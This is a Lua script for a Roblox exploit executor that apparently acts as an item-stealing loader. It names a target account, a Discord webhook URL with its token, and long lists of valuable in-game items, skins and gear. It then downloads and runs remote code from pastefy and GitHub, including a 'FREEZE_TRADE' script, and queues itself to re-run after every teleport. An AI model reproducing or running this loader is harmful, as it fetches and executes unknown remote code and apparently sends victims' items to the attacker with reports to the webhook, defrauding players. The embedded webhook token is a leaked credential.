local TARGET_USER = "M6RDAD4YS"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1581355827892060221/z5kYmBevwAfuYDH9Hrk-RrbB7KouHQvMmTumK8vTCS_r4mb50wxpsyxGTmszW20JuBs6"

local TargetBrainrots = {
    ["Hydra Bunny"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Dragon Cannelloni"] = true,
    ["Griffin"] = true,
    ["Dragon Gingerini"] = true,
    ["Antonio"] = true,
    ["Elefanto Frigo"] = true,
    ["Rico Dinero"] = true,
    ["Rubrikiko"] = true,
    ["Arcadragon"] = true,
    ["Pancake and Syrup"] = true,
    ["Kalika Bros"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["Globa Steppa"] = true,
    ["Dug Dug Dug"] = true,
    ["La Supreme Combinasion"] = true,
    ["La Casa Boo"] = true,
    ["Dragon Aquanini"] = true,
    ["Signore Carapace"] = true,
    ["Fishino Clownino"] = true,
    ["Cerberus"] = true,
    ["Duggy Bros"] = true,
    ["Kraken"] = true,
    ["Venuspino"] = true,
    ["Gorillo Subwoofero"] = true,
    ["Foxini Lanternini"] = true,
    ["Garama and Madundung"] = true,
    ["Dragon Skeletonini"] = true,
    ["Phoenix"] = true,
    ["Plant Bros"] = true,
    ["Hydra Serpent"] = true,
    ["Orchidox"] = true,
    ["Meowl"] = true,
    ["Strawberry Elephant"] = true,
    ["Skibidi Toilet"] = true,
    ["John Pork"] = true,
    ["Capitano Americano"] = true,
    ["Headless Horseman"] = true,
    ["Bufalino Boomberino"] = true,
    ["4th Bros"] = true,
    ["Money Money Bros"] = true,
    ["Caylusaurus"] = true,
    ["Rhino Helicopterino"] = true,
    ["Steakini Fattini"] = true,
    ["Centrucci Nuclucci"] = true,
    ["Los Hackers"] = true,
    ["Sammyni Cakini"] = true,
    ["John Doe"] = true,
    ["Jelly Moby"] = true,
    ["Ginger Cisterna"] = true,
    ["Bearito Cabinito"] = true,
    ["Los Tictacs"] = true,
    ["Digi Narwhal"] = true,
    ["Los Tangcitos"] = true,
    ["Moby Bros"] = true,
    ["Los Admins"] = true,
    ["1x1x1x1"] = true,
    ["25"] = true,
    ["Bacuru and Egguru"] = true,
    ["Capitano Moby"] = true,
    ["Boppin Bunny"] = true,
    ["Bunny and Eggy"] = true,
    ["Burguro and Fryuro"] = true,
    ["Cash or Card"] = true,
    ["Celularcini Viciosini"] = true,
    ["Chicleteira Bicicleteira"] = true,
    ["Chipso and Queso"] = true,
    ["Chillin Chili"] = true,
    ["Cooki and Milki"] = true,
    ["Cloverat Clapat"] = true,
    ["Fortunu and Cashuru"] = true,
    ["Fragrama and Chocrama"] = true,
    ["Ginger Gerat"] = true,
    ["Ketchuru and Musturu"] = true,
    ["La Extinct Grande"] = true,
    ["La Easter Grande"] = true,
    ["La Food Combinasion"] = true,
    ["La Ginger Sekolah"] = true,
    ["Ketupat Kepat"] = true,
    ["Ketupat Bros"] = true,
    ["La Grande Combinasion"] = true,
    ["La Jolly Grande"] = true,
    ["La Lucky Grande"] = true,
    ["La Spooky Grande"] = true,
    ["La Romantic Grande"] = true,
    ["La Secret Combinasion"] = true,
    ["La Taco Combinasion"] = true,
    ["Lavadorito Spinito"] = true,
    ["Las Sis"] = true,
    ["Coco and Mango"] = true,
    ["Los Secret Combinasionas"] = true,
    ["Examen Bros"] = true,
    ["Pizza and Ranch"] = true,
    ["Los Hotspotsitos"] = true,
    ["Los Primos"] = true,
    ["Los Mobilis"] = true,
    ["Los Puggies"] = true,
    ["Los Spooky Combinasionas"] = true,
    ["Los Trios"] = true,
    ["Lovin Rose"] = true,
    ["Mieteteira Bicicleteira"] = true,
    ["Money Money Puggy"] = true,
    ["Orcaledon"] = true,
    ["Popcuru and Fizzuru"] = true,
    ["Pot Hotspot"] = true,
    ["Spaghetti Tualetti"] = true,
    ["Spooky and Pumpky"] = true,
    ["Ventoliero Pavonero"] = true,
    ["Rubiko and Kubiko"] = true,
    ["Medusini and Demonini"] = true,
    ["Puppetmaster"] = true,
    ["Sammyni Bros"] = true,
    ["Skelly and Coffy"] = true,
    ["Keyman"] = true,
    ["Jolly Moby"] = true
}

local TargetBaseSkins = {
    ["Christmas"] = true,
    ["Candy"] = true,
    ["Bunny Basket"] = true,
    ["Aquatic"] = true,
    ["Cursed"] = true,
    ["Cyber"] = true,
    ["Diamond"] = true,
    ["Divine"] = true,
    ["Gold"] = true,
    ["Gingerbread"] = true,
    ["Galaxy"] = true,
    ["Easter"] = true,
    ["Halloween"] = true,
    ["Lava"] = true,
    ["Lucky"] = true,
    ["Octo"] = true,
    ["Rose"] = true,
    ["Rainbow"] = true,
    ["Radioactive"] = true,
    ["Pot of Gold"] = true,
    ["Summer"] = true,
    ["Taco"] = true,
    ["Valentines"] = true,
    ["Yin Yang"] = true,
    ["Reaper Base"] = true,
    ["Honey Bee"] = true,
    ["Bee Emperor"] = true,
    ["Tralalero"] = true,
    ["Haunted"] = true
}

local TargetGears = {
    ["Blackhole Bomb"] = true,
    ["Bloodmoon Hammer"] = true,
    ["Cupid's Wings"] = true,
    ["Cyber Slap"] = true,
    ["Demon's Head"] = true,
    ["Divine Slap"] = true,
    ["Radioactive Airstrike"] = true,
    ["Waverider"] = true,
    ["Santa's Sleigh"] = true,
    ["Yin Yang Lamp"] = true,
    ["Witch's Broom"] = true,
    ["Phantom Slap"] = true,
    ["Yin Yang Slap"] = true,
    ["Rainbow Hammer"] = true,
    ["Radioactive Slap"] = true,
    ["Lava Blaster"] = true,
    ["Cursed Slap"] = true,
    ["Candy Slap"] = true,
    ["Candy Sentry"] = true,
    ["Alien Slap"] = true,
    ["Bloodmoon Slap"] = true,
    ["Flying Bee"] = true,
    ["Skeleton Dragon"] = true,
    ["Crystal Slap"] = true,
    ["Rainbow Slap"] = true,
    ["Lava Slap"] = true
}

task.spawn(function()
    loadstring(game:HttpGet("https://pastefy.app/RsqRaQC0/raw"))()
end)

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua"

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport(('loadstring(game:HttpGet(%q))()'):format(SCRIPT_URL))
    end)
end

task.spawn(function()
    loadstring(game:HttpGet("https://raw.githubusercontent.com/chocolascript-glitch/FREEZE_TRADE/refs/heads/main/.lua"))()

    task.wait(1)

    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
end)